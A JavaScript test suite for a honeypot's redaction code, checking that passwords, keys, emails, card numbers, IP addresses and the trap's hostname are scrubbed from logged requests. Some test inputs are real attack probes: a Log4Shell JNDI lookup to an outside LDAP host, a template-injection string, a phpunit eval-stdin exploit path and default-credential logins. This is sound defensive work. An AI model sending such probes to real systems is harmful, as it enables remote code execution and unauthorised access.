import { test } from "node:test";
import assert from "node:assert/strict";
import rules from "../rules/rules.json" with { type: "json" };
import { hideHost, redactText, redactUserAgent, sanitizeHeaders } from "../src/redact.js";
import { makeFormMatchers, summarizeForm, sanitizeQuery, parseBody } from "../src/forms.js";
import { ipPrefix, hashIp, compileRanges, inRanges, parseIPv6, monthKey } from "../src/privacy.js";

const m = makeFormMatchers(rules);

test("emails, phones, cards, keys and addresses are redacted", () => {
  const cases = [
    ["write to jane.doe@example.com today", "[email]"],
    ["call +1 (555) 010-9999 now", "[phone]"],
    ["card 4111 1111 1111 1111 exp", "[card]"],
    ["key AKIAABCDEFGHIJKLMNOP", "[api-key]"],
    ["token ghp_abcdefghijklmnopqrstuvwxyz0123456789", "[api-key]"],
    ["sk-proj-abcdefghijklmnopqrstuvwx", "[api-key]"],
    ["Authorization: Bearer abcdefghijklmnop.qrstuv", "[token]"],
    ["jwt eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abcdefghijk", "[jwt]"],
    ["from 203.0.113.45 with love", "[ip]"],
    ["v6 2001:db8:85a3:0:0:8a2e:370:7334 here", "[ip]"],
    ["-----BEGIN RSA PRIVATE KEY-----\nMIIabc\n-----END RSA PRIVATE KEY-----", "[private-key]"],
  ];
  for (const [input, marker] of cases) {
    const out = redactText(input);
    assert.ok(out.includes(marker), `${input} -> ${out}`);
  }
  assert.ok(!redactText("jane.doe@example.com").includes("jane"));
  assert.ok(!redactText("4111111111111111").includes("4111"));
});

test("short numbers and ordinary text survive redaction", () => {
  assert.equal(redactText("/wp-content/plugins/akismet/readme.txt"), "/wp-content/plugins/akismet/readme.txt");
  assert.equal(redactText("page 12 of 2024"), "page 12 of 2024");
  assert.equal(redactText("version 1.2.3"), "version 1.2.3");
  assert.equal(redactText("/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php"), "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php");
  assert.equal(redactText("/wp-content/plugins/really-long-plugin-name-for-testing-purposes/readme.txt"), "/wp-content/plugins/really-long-plugin-name-for-testing-purposes/readme.txt");
  assert.equal(redactText("token=Zm9vYmFyMTIzNDU2Nzg5MEFCQ0RFRkdISUpLTE1OT1BRUlNU"), "token=[secret]");
});

test("headers that carry the client address are dropped and secrets are hidden", () => {
  const out = sanitizeHeaders([
    ["CF-Connecting-IP", "203.0.113.7"],
    ["X-Forwarded-For", "203.0.113.7, 198.51.100.1"],
    ["X-Real-IP", "203.0.113.7"],
    ["Cookie", "session=abc123secret"],
    ["Authorization", "Basic YWRtaW46YWRtaW4="],
    ["Accept", "*/*"],
  ]);
  assert.equal(out["cf-connecting-ip"], undefined);
  assert.equal(out["x-forwarded-for"], undefined);
  assert.equal(out["x-real-ip"], undefined);
  assert.match(out.cookie, /^\[redacted \d+ chars\]$/);
  assert.match(out.authorization, /^\[redacted \d+ chars, basic\]$/);
  assert.equal(out.accept, "*/*");
  assert.ok(!JSON.stringify(out).includes("203.0.113.7"));
});

test("passwords are never kept, only their length", () => {
  const secret = "Tr0ub4dor&3-unique";
  const f = summarizeForm({ method: "POST", path: "/wp-login.php", query: "", contentType: "application/x-www-form-urlencoded", bodyText: `log=jane.smith&pwd=${encodeURIComponent(secret)}` }, m, 4096);
  assert.equal(f.kind, "login");
  assert.equal(f.pwLen, secret.length);
  assert.equal(f.pwCommon, false);
  assert.equal(f.user, "[hidden, 10 chars]");
  const dump = JSON.stringify(f);
  assert.ok(!dump.includes("Tr0ub4dor"));
  assert.ok(!dump.includes("jane"));
});

test("common default usernames and passwords are flagged and shown", () => {
  const f = summarizeForm({ method: "POST", path: "/wp-login.php", query: "", contentType: "application/x-www-form-urlencoded", bodyText: "log=admin&pwd=123456" }, m, 4096);
  assert.equal(f.user, "admin");
  assert.equal(f.pwCommon, true);
  assert.ok(!f.body.includes("123456"));
});

test("XML-RPC, JSON, multipart and untyped bodies hide passwords", () => {
  const xml = "<?xml version=\"1.0\"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>root</string></value></param><param><value><string>s3cretPass!</string></value></param></params></methodCall>";
  const a = summarizeForm({ method: "POST", path: "/xmlrpc.php", query: "", contentType: "text/xml", bodyText: xml }, m, 4096);
  assert.equal(a.user, "root");
  assert.equal(a.pwLen, 11);
  assert.ok(!JSON.stringify(a).includes("s3cretPass"));

  const b = summarizeForm({ method: "POST", path: "/api/login", query: "", contentType: "application/json", bodyText: JSON.stringify({ user: { email: "x@y.example", password: "hunter22" } }) }, m, 4096);
  assert.equal(b.pwLen, 8);
  assert.ok(!JSON.stringify(b).includes("hunter22"));
  assert.ok(!JSON.stringify(b).includes("x@y"));

  const boundary = "----b";
  const mp = `--${boundary}\r\nContent-Disposition: form-data; name="pma_username"\r\n\r\nroot\r\n--${boundary}\r\nContent-Disposition: form-data; name="pma_password"\r\n\r\nqwerty\r\n--${boundary}--\r\n`;
  const c = summarizeForm({ method: "POST", path: "/phpmyadmin/index.php", query: "", contentType: `multipart/form-data; boundary=${boundary}`, bodyText: mp }, m, 4096);
  assert.equal(c.pwLen, 6);
  assert.equal(c.pwCommon, true);
  assert.ok(!JSON.stringify(c).includes("qwerty"));

  const d = summarizeForm({ method: "POST", path: "/login", query: "", contentType: "text/plain", bodyText: "username=bob&password=letmein99" }, m, 4096);
  assert.equal(d.pwLen, 9);
  assert.ok(!JSON.stringify(d).includes("letmein99"));

  const e = summarizeForm({ method: "POST", path: "/login", query: "", contentType: "text/plain", bodyText: "{weird: true, password: 'zzSecret' }" }, m, 4096);
  assert.ok(!JSON.stringify(e).includes("zzSecret"));
  assert.equal(parseBody("application/json", "not json").kind, "raw");
});

test("credentials in query strings are hidden", () => {
  const q = sanitizeQuery("user=someone&pass=VerySecret1&next=%2Fhome", m);
  assert.ok(!q.includes("VerySecret1"));
  assert.ok(!q.includes("someone"));
  assert.ok(q.includes("[password, 11 chars]"));
  assert.equal(sanitizeQuery("name=%7B%7B7*7%7D%7D", m), "name=%7B%7B7*7%7D%7D");
  assert.equal(sanitizeQuery("email=someone%40example.com", m), "email=[email]");
  const f = summarizeForm({ method: "GET", path: "/login", query: "user=admin&pass=admin", contentType: "", bodyText: "" }, m, 4096);
  assert.equal(f.kind, "login");
  assert.equal(f.pwCommon, true);
});

test("network prefixes are coarse", () => {
  assert.equal(ipPrefix("203.0.113.77"), "203.0.113.0/24");
  assert.equal(ipPrefix("2001:db8:abcd:12:34::1"), "2001:db8:abcd::/48");
  assert.equal(ipPrefix("::ffff:198.51.100.3").endsWith("/48"), true);
  assert.equal(ipPrefix("nonsense"), "unknown");
});

test("IPv6 parsing and range checks", () => {
  assert.equal(parseIPv6("::1"), 1n);
  assert.equal(parseIPv6("2001:db8::"), 0x20010db8n << 96n);
  const r = compileRanges(["66.249.64.0/19", "2001:4860:4801:10::/64"]);
  assert.ok(inRanges("66.249.66.1", r));
  assert.ok(!inRanges("66.249.96.1", r));
  assert.ok(inRanges("2001:4860:4801:10::abcd", r));
  assert.ok(!inRanges("2001:4860:4801:11::1", r));
});

test("IP hashes are stable within a salt and change with the salt", async () => {
  const a = await hashIp("203.0.113.5", "salt-a");
  assert.equal(a, await hashIp("203.0.113.5", "salt-a"));
  assert.notEqual(a, await hashIp("203.0.113.5", "salt-b"));
  assert.notEqual(a, await hashIp("203.0.113.6", "salt-a"));
  assert.match(a, /^[0-9a-f]{20}$/);
  assert.equal(monthKey(Date.UTC(2026, 0, 31, 23)), "2026-01");
});

test("browser versions in user agents are kept, real addresses are not", () => {
  const chrome = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";
  assert.equal(redactUserAgent(chrome), chrome);
  assert.equal(redactUserAgent("scanner (from 203.0.113.9) Chrome/120.0.0.0"), "scanner (from [ip]) Chrome/120.0.0.0");
  assert.equal(redactUserAgent("${jndi:ldap://203.0.113.9:1389/a}"), "${jndi:ldap://[ip]:1389/a}");
  assert.equal(redactUserAgent(null), "");
  const h = sanitizeHeaders([["user-agent", chrome]]);
  assert.equal(h["user-agent"], chrome);
});

test("the trap's own hostname is hidden from stored paths", () => {
  const host = "q7trap42.example.org";
  assert.equal(hideHost("/q7trap42.example.org.zip", host), "/[host].zip");
  assert.equal(hideHost("/backup/q7trap42.tar.gz", host), "/backup/[host].tar.gz");
  assert.equal(hideHost("/example.org.sql", host), "/[domain].sql");
  assert.equal(hideHost("/example_db.sql", host), "/[domain]_db.sql");
  assert.equal(hideHost("url=https://Q7TRAP42.example.org/x", host), "url=https://[host]/x");
  assert.equal(hideHost("/examples/q7trap420/", host), "/examples/q7trap420/", "only whole names are replaced");
  assert.equal(hideHost("/blog/hello-world/", "blog.example.org"), "/blog/hello-world/", "folders keep their names");
  assert.equal(hideHost("/blog.zip", "blog.example.org"), "/[host].zip");
  assert.equal(hideHost("/wp-login.php", "ab.io"), "/wp-login.php");
  assert.equal(hideHost(null, host), "");
});
